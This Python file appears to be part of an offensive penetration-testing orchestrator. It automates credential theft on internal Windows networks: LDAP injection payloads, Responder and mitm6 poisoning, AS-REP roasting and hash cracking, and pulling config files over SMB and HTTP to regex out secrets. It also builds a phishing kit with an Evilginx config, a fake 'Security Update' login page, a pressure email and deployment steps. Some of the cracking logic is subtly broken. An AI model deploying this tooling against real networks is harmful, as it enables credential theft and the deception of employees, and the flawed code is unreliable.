#!/usr/bin/env python3
"""
Enhanced Credential Acquisition Handlers for ahualli_internal_orchestrator.py

Based on analysis of conference presentations focusing on initial access and credential acquisition.
These handlers prioritize getting valid user credentials through various techniques.

Key Focus Areas:
1. LDAP enumeration and attacks
2. IPv6 network exploitation  
3. Responder/LLMNR poisoning
4. Internal phishing with Evilginx
5. Configuration file credential harvesting
6. Kerberos pre-authentication attacks
7. mDNS and multicast exploitation
"""

from pathlib import Path
from typing import List
import subprocess
import time
import re
import json
import os

def enhanced_network_discovery(state, targets: str, domain: str = None):
    """
    Enhanced network discovery using IPv6, mDNS, and LLMNR
    Based on: Conference presentations on IPv6 exploitation and multicast abuse
    """
    state.log(step="enhanced_network_discovery_start", targets=targets)
    out_dir = state.out_dir / "network_discovery"
    out_dir.mkdir(exist_ok=True)
    
    discovered_hosts = []
    
    # 1. IPv6 neighbor discovery and enumeration
    state.log(step="ipv6_discovery_start")
    
    # Discover IPv6 networks
    cmd_ipv6_scan = ["nmap", "-6", "-sn", "--script", "ipv6-node-info", targets]
    rc, out, err = run(cmd_ipv6_scan, timeout=300, cwd=out_dir)
    
    if rc == 0:
        ipv6_hosts = re.findall(r'([0-9a-fA-F:]+)', out)
        discovered_hosts.extend(ipv6_hosts)
        write_text(out_dir / "ipv6_discovery.txt", out)
        state.log(step="ipv6_discovery_complete", hosts_found=len(ipv6_hosts))
    
    # 2. mDNS enumeration
    state.log(step="mdns_enumeration_start")
    
    cmd_mdns = ["avahi-browse", "-a", "-t", "-r"]
    rc, out, err = run(cmd_mdns, timeout=120, cwd=out_dir)
    
    if rc == 0:
        write_text(out_dir / "mdns_services.txt", out)
        # Parse mDNS services for interesting targets
        mdns_hosts = re.findall(r'hostname = \[(.*?)\]', out)
        discovered_hosts.extend(mdns_hosts)
        state.log(step="mdns_enumeration_complete", services_found=len(mdns_hosts))
    
    # 3. LLMNR/NBT-NS monitoring (passive)
    state.log(step="llmnr_monitoring_start")
    
    cmd_llmnr = ["responder", "-I", "eth0", "-A", "-v"]  # Analyze mode only
    rc, out, err = run(cmd_llmnr, timeout=60, cwd=out_dir)
    
    write_text(out_dir / "llmnr_analysis.txt", out)
    
    # 4. SMB/NetBIOS enumeration on discovered hosts
    unique_hosts = list(set(discovered_hosts))
    for host in unique_hosts[:20]:  # Limit to top 20 hosts
        cmd_smb = ["smbclient", "-L", host, "-N"]
        rc, out, _ = run(cmd_smb, timeout=30, cwd=out_dir)
        
        if rc == 0:
            write_text(out_dir / f"smb_enum_{safe_name(host)}.txt", out)
    
    state.log(step="enhanced_network_discovery_complete", total_hosts=len(unique_hosts))
    return unique_hosts

def ldap_credential_discovery(state, domain: str, dc_ip: str):
    """
    LDAP enumeration for credential discovery
    Based on: Conference presentations on LDAP attacks and anonymous enumeration
    """
    state.log(step="ldap_credential_discovery_start", domain=domain)
    out_dir = state.out_dir / "ldap_discovery"
    out_dir.mkdir(exist_ok=True)
    
    discovered_creds = []
    
    # 1. Anonymous LDAP bind attempt
    base_dn = f"DC={domain.replace('.', ',DC=')}"
    
    # Try anonymous bind and enumerate users
    cmd_anon = ["ldapsearch", "-x", "-h", dc_ip, "-b", base_dn, 
               "(objectClass=user)", "sAMAccountName", "description", "info"]
    rc, out, err = run(cmd_anon, timeout=300, cwd=out_dir)
    
    if rc == 0:
        write_text(out_dir / "anonymous_ldap_users.txt", out)
        
        # Parse users with descriptions that might contain passwords
        desc_lines = [line for line in out.splitlines() 
                     if 'description:' in line.lower() or 'info:' in line.lower()]
        
        password_patterns = [
            r'password[:\s]*([^\s\n]+)',
            r'pass[:\s]*([^\s\n]+)', 
            r'pwd[:\s]*([^\s\n]+)',
            r'(Welcome\d+)', r'(Summer\d+)', r'(Winter\d+)',
            r'(Password\d+)', r'(Admin\d+)'
        ]
        
        for line in desc_lines:
            for pattern in password_patterns:
                matches = re.finditer(pattern, line, re.IGNORECASE)
                for match in matches:
                    potential_pass = match.group(1)
                    discovered_creds.append({
                        'source': 'ldap_description',
                        'username': 'unknown',
                        'password': potential_pass,
                        'confidence': 0.6
                    })
        
        # Extract usernames
        usernames = re.findall(r'sAMAccountName:\s*([^\s\n]+)', out)
        write_text(state.paths["users"], '\n'.join(usernames))
        
        state.log(step="ldap_anonymous_success", users_found=len(usernames), 
                 potential_creds=len(discovered_creds))
    
    # 2. LDAP null session enumeration
    cmd_null = ["enum4linux", "-a", dc_ip]
    rc, out, err = run(cmd_null, timeout=600, cwd=out_dir)
    
    if rc == 0:
        write_text(out_dir / "enum4linux_output.txt", out)
        
        # Parse for default accounts or weak passwords
        if "password policy" in out.lower():
            policy_section = out[out.lower().find("password policy"):out.lower().find("password policy") + 1000]
            write_text(out_dir / "password_policy.txt", policy_section)
    
    # 3. Try common LDAP injection/bypass attempts
    ldap_payloads = [
        "*)(uid=*))(|(uid=*",
        "*)(|(password=*))",
        "admin)(&(password=*)",
        "*))%00"
    ]
    
    for payload in ldap_payloads:
        cmd_inject = ["ldapsearch", "-x", "-h", dc_ip, "-b", base_dn,
                     f"(sAMAccountName={payload})", "sAMAccountName"]
        rc, out, _ = run(cmd_inject, timeout=60, cwd=out_dir)
        
        if rc == 0 and "sAMAccountName:" in out:
            write_text(out_dir / f"ldap_injection_{safe_name(payload)}.txt", out)
            state.log(step="ldap_injection_response", payload=payload)
    
    return discovered_creds

def internal_phishing_setup(state, domain: str):
    """
    Deploy Evilginx internally for credential harvesting
    Based on: Conference presentations on internal phishing and social engineering
    """
    state.log(step="internal_phishing_start", domain=domain)
    out_dir = state.out_dir / "internal_phishing"
    out_dir.mkdir(exist_ok=True)
    
    # 1. Setup Evilginx configuration
    evilginx_config = f"""
# Evilginx configuration for internal phishing
domain {domain}
subdomain www
    
# Target common internal portals
phishlet o365 hostname portal.{domain}
phishlet o365 enable
    
# Capture credentials
sessions
"""
    
    config_file = out_dir / "evilginx_config.txt"
    write_text(config_file, evilginx_config)
    
    # 2. Generate phishing page (simulation - actual deployment requires careful setup)
    phishing_html = f"""
<!DOCTYPE html>
<html>
<head>
    <title>Security Update Required - {domain}</title>
    <style>
        body {{ font-family: Arial; margin: 40px; }}
        .warning {{ background: #fff3cd; border: 1px solid #ffeaa7; padding: 20px; }}
        .form {{ margin-top: 20px; }}
        input {{ width: 300px; padding: 10px; margin: 5px; }}
        button {{ background: #007bff; color: white; padding: 10px 20px; border: none; }}
    </style>
</head>
<body>
    <div class="warning">
        <h2>⚠️ Security Update Required</h2>
        <p>Your account credentials need to be verified due to recent security updates.</p>
        <p>Please enter your domain credentials to continue:</p>
        
        <form class="form" action="/capture" method="post">
            <br><input type="text" name="username" placeholder="Username" required>
            <br><input type="password" name="password" placeholder="Password" required>
            <br><button type="submit">Verify Credentials</button>
        </form>
    </div>
</body>
</html>
"""
    
    write_text(out_dir / "phishing_page.html", phishing_html)
    
    # 3. Generate email template for internal phishing
    email_template = f"""
Subject: Urgent: Security Update Required for {domain}

Dear Team Member,

Our IT Security team has identified the need for an immediate security update to protect against recent threats.

Action Required:
1. Click the link below to verify your credentials
2. Enter your domain username and password
3. Complete the security verification process

Security Portal: http://portal.{domain}/security-update

This update must be completed within 24 hours to maintain system access.

Thank you for your cooperation.

IT Security Team
{domain}
"""
    
    write_text(out_dir / "phishing_email.txt", email_template)
    
    # 4. Log the setup for manual deployment
    state.log(step="internal_phishing_setup_complete", 
             config_file=str(config_file),
             phishing_page=str(out_dir / "phishing_page.html"),
             email_template=str(out_dir / "phishing_email.txt"))
    
    # Note: Actual Evilginx deployment requires manual setup due to complexity
    instructions = f"""
MANUAL DEPLOYMENT INSTRUCTIONS:

1. Install Evilginx on Kali:
   go install github.com/kgretzky/evilginx2@latest

2. Setup DNS:
   - Point *.{domain} to your Evilginx server
   - Configure certificates

3. Run Evilginx:
   sudo evilginx -p phishlets/
   
4. Load configuration:
   config import {config_file}

5. Deploy phishing page and send emails

Generated files ready for deployment in: {out_dir}
"""
    
    write_text(out_dir / "deployment_instructions.txt", instructions)
    
    return True

def configuration_credential_harvesting(state, discovered_hosts: List[str]):
    """
    Harvest credentials from configuration files and services
    Based on: Conference presentations on configuration management exploitation
    """
    state.log(step="config_credential_harvesting_start", hosts=len(discovered_hosts))
    out_dir = state.out_dir / "config_harvesting"
    out_dir.mkdir(exist_ok=True)
    
    harvested_creds = []
    
    # Common configuration file locations and patterns
    config_targets = [
        # Web server configs
        "/etc/apache2/apache2.conf",
        "/etc/nginx/nginx.conf",
        "/var/www/html/web.config",
        "/var/www/html/config.php",
        
        # Database configs
        "/etc/mysql/my.cnf",
        "/etc/postgresql/postgresql.conf",
        
        # Application configs
        "/opt/*/config/*",
        "/home/*/.*rc",
        "/home/*/.ssh/config",
        
        # Windows equivalents
        "C:\\inetpub\\wwwroot\\web.config",
        "C:\\Windows\\System32\\inetsrv\\config\\*",
        "C:\\Program Files\\*\\config\\*"
    ]
    
    # Credential patterns to search for
    cred_patterns = [
        r'password["\s]*[:=]["\s]*([^"\s\n;]+)',
        r'passwd["\s]*[:=]["\s]*([^"\s\n;]+)', 
        r'pwd["\s]*[:=]["\s]*([^"\s\n;]+)',
        r'secret["\s]*[:=]["\s]*([^"\s\n;]+)',
        r'key["\s]*[:=]["\s]*([^"\s\n;]+)',
        r'token["\s]*[:=]["\s]*([^"\s\n;]+)',
        r'connectionString["\s]*[:=]["\s]*([^"\n;]+)',
        r'server["\s]*[:=]["\s]*([^"\s\n;]+).*password["\s]*[:=]["\s]*([^"\s\n;]+)'
    ]
    
    for host in discovered_hosts[:10]:  # Limit to 10 hosts
        state.log(step="config_harvest_host", host=host)
        
        # Try to access common config locations via SMB
        for config_path in config_targets[:5]:  # Limit paths per host
            try:
                # Try SMB access first
                cmd_smb = ["smbclient", f"//{host}/c$", "-N", "-c", f"get {config_path.replace('/', '\\\\')} -"]
                rc, out, _ = run(cmd_smb, timeout=30, cwd=out_dir)
                
                if rc == 0 and out:
                    # Search for credentials in the output
                    for pattern in cred_patterns:
                        matches = re.finditer(pattern, out, re.IGNORECASE)
                        for match in matches:
                            credential = match.group(1) if len(match.groups()) == 1 else match.group(2)
                            if len(credential) > 3:  # Filter very short matches
                                harvested_creds.append({
                                    'source': f'config_file:{host}:{config_path}',
                                    'credential': credential,
                                    'pattern': pattern,
                                    'confidence': 0.7
                                })
                    
                    write_text(out_dir / f"config_{safe_name(host)}_{safe_name(config_path)}.txt", out)
                
            except Exception as e:
                state.log(step="config_harvest_error", host=host, path=config_path, error=str(e))
        
        # Try HTTP/HTTPS for web configs
        for protocol in ['http', 'https']:
            for path in ['/web.config', '/config.php', '/.env', '/settings.json']:
                try:
                    import requests
                    url = f"{protocol}://{host}{path}"
                    r = requests.get(url, timeout=10, verify=False)
                    
                    if r.status_code == 200:
                        content = r.text
                        
                        # Search for credentials
                        for pattern in cred_patterns:
                            matches = re.finditer(pattern, content, re.IGNORECASE)
                            for match in matches:
                                credential = match.group(1) if len(match.groups()) == 1 else match.group(2)
                                if len(credential) > 3:
                                    harvested_creds.append({
                                        'source': f'web_config:{url}',
                                        'credential': credential,
                                        'pattern': pattern,
                                        'confidence': 0.8
                                    })
                        
                        write_text(out_dir / f"web_config_{safe_name(host)}_{safe_name(path)}.txt", content)
                
                except Exception as e:
                    continue
    
    # Save harvested credentials
    if harvested_creds:
        with open(out_dir / "harvested_credentials.json", 'w') as f:
            json.dump(harvested_creds, f, indent=2)
        
        state.log(step="config_credential_harvesting_complete", 
                 credentials_found=len(harvested_creds))
    
    return harvested_creds

def kerberos_preauth_attacks(state, domain: str, dc_ip: str, usernames: List[str]):
    """
    Kerberos pre-authentication attacks for credential discovery
    Based on: Conference presentations on Kerberos exploitation
    """
    state.log(step="kerberos_preauth_start", domain=domain, users=len(usernames))
    out_dir = state.out_dir / "kerberos_preauth"
    out_dir.mkdir(exist_ok=True)
    
    # 1. AS-REP Roasting (users without pre-auth required)
    asrep_hashes = []
    
    for username in usernames[:50]:  # Limit to 50 users
        cmd_asrep = ["impacket-GetNPUsers", f"{domain}/{username}", "-no-pass", 
                    "-dc-ip", dc_ip, "-format", "hashcat"]
        rc, out, err = run(cmd_asrep, timeout=60, cwd=out_dir)
        
        if rc == 0 and "$krb5asrep$" in out:
            asrep_hashes.append(out.strip())
            state.log(step="asrep_hash_found", user=username)
    
    if asrep_hashes:
        write_text(out_dir / "asrep_hashes.txt", '\n'.join(asrep_hashes))
        
        # Try to crack with common passwords
        common_passwords = [
            "Password123!", "Welcome123!", "Summer2024!", "Admin123!",
            "Password1", "123456", "password", f"{domain}123!"
        ]
        
        for password in common_passwords:
            # Use hashcat or john to crack
            cmd_crack = ["hashcat", "-m", "18200", str(out_dir / "asrep_hashes.txt"), 
                        "--single", "--quiet", "--show"]
            rc, out, err = run(cmd_crack, timeout=300, cwd=out_dir)
            
            if rc == 0 and out:
                write_text(out_dir / "cracked_asrep.txt", out)
                state.log(step="asrep_cracked", password=password)
                break
    
    # 2. Kerberoasting (if we have any valid creds)
    # This would be called later in the pipeline once we have credentials
    
    state.log(step="kerberos_preauth_complete", asrep_hashes=len(asrep_hashes))
    return asrep_hashes

def advanced_responder_attacks(state, interface: str = "eth0", duration: int = 300):
    """
    Advanced Responder attacks with IPv6 and multicast exploitation
    Based on: Conference presentations on network protocol exploitation
    """
    state.log(step="advanced_responder_start", interface=interface, duration=duration)
    out_dir = state.out_dir / "advanced_responder"
    out_dir.mkdir(exist_ok=True)
    
    captured_hashes = []
    
    # 1. Standard Responder with all protocols
    responder_cmd = [
        "responder", "-I", interface, "-rdwv", 
        "--lm", "--disable-ess", "--force-wpad"
    ]
    
    # Run Responder in background
    responder_proc = subprocess.Popen(
        responder_cmd, 
        stdout=subprocess.PIPE, 
        stderr=subprocess.PIPE,
        cwd=out_dir
    )
    
    # 2. IPv6 Router Advertisement attacks (if IPv6 detected)
    ipv6_cmd = ["mitm6", "-d", "example.com", "-i", interface]
    ipv6_proc = subprocess.Popen(
        ipv6_cmd,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE, 
        cwd=out_dir
    )
    
    # 3. Wait for specified duration
    time.sleep(duration)
    
    # 4. Stop processes and collect results
    responder_proc.terminate()
    ipv6_proc.terminate()
    
    try:
        out, err = responder_proc.communicate(timeout=10)
        write_text(out_dir / "responder_output.txt", out.decode())
        
        # Parse Responder logs for captured hashes
        responder_logs = "/usr/share/responder/logs/"
        if os.path.exists(responder_logs):
            for log_file in os.listdir(responder_logs):
                if log_file.endswith('.txt'):
                    log_path = os.path.join(responder_logs, log_file)
                    with open(log_path, 'r') as f:
                        content = f.read()
                        if '::' in content:  # Hash format
                            captured_hashes.append(content)
    except:
        pass
    
    try:
        out, err = ipv6_proc.communicate(timeout=10)
        write_text(out_dir / "mitm6_output.txt", out.decode())
    except:
        pass
    
    # 5. If hashes captured, attempt to crack them
    if captured_hashes:
        all_hashes = '\n'.join(captured_hashes)
        write_text(out_dir / "captured_hashes.txt", all_hashes)
        
        # Try cracking with hashcat
        cmd_crack = ["hashcat", "-m", "5600", str(out_dir / "captured_hashes.txt"), 
                    "/usr/share/wordlists/rockyou.txt", "--quiet"]
        rc, out, err = run(cmd_crack, timeout=1800, cwd=out_dir)  # 30 min timeout
        
        if rc == 0:
            write_text(out_dir / "cracked_hashes.txt", out)
    
    state.log(step="advanced_responder_complete", hashes_captured=len(captured_hashes))
    return captured_hashes

# Helper functions
def run(cmd: List[str], timeout: int = 900, cwd=None):
    """Execute command and return (returncode, stdout, stderr)"""
    try:
        p = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, cwd=cwd)
        out, err = p.communicate(timeout=timeout)
        return p.returncode, out.decode(errors="ignore"), err.decode(errors="ignore")
    except subprocess.TimeoutExpired:
        p.kill()
        return 124, "", f"Timeout after {timeout}s"
    except Exception as e:
        return -1, "", str(e)

def write_text(path: Path, content: str):
    """Write text to file"""
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(content)

def safe_name(s: str) -> str:
    """Make string safe for filename"""
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", s)[:120]